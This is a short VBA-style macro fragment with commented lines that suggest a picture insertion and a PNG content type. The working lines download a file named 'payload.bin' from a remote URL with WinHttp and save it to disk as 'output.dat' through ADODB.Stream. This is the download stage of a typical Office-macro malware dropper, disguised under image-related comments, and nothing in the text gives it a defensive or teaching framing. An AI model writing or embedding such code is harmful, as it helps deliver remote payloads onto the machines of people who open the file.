' Shapes.AddPicture("preview.png", 0, -1, 0, 0, -1, -1)
' Content-Type: "image/png"
Set req = CreateObject("WinHttp.WinHttpRequest.5.1")
req.Open "GET", "https://example.com/payload.bin", False
req.Send
Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.Write req.ResponseBody
stream.SaveToFile "output.dat", 2
stream.Close
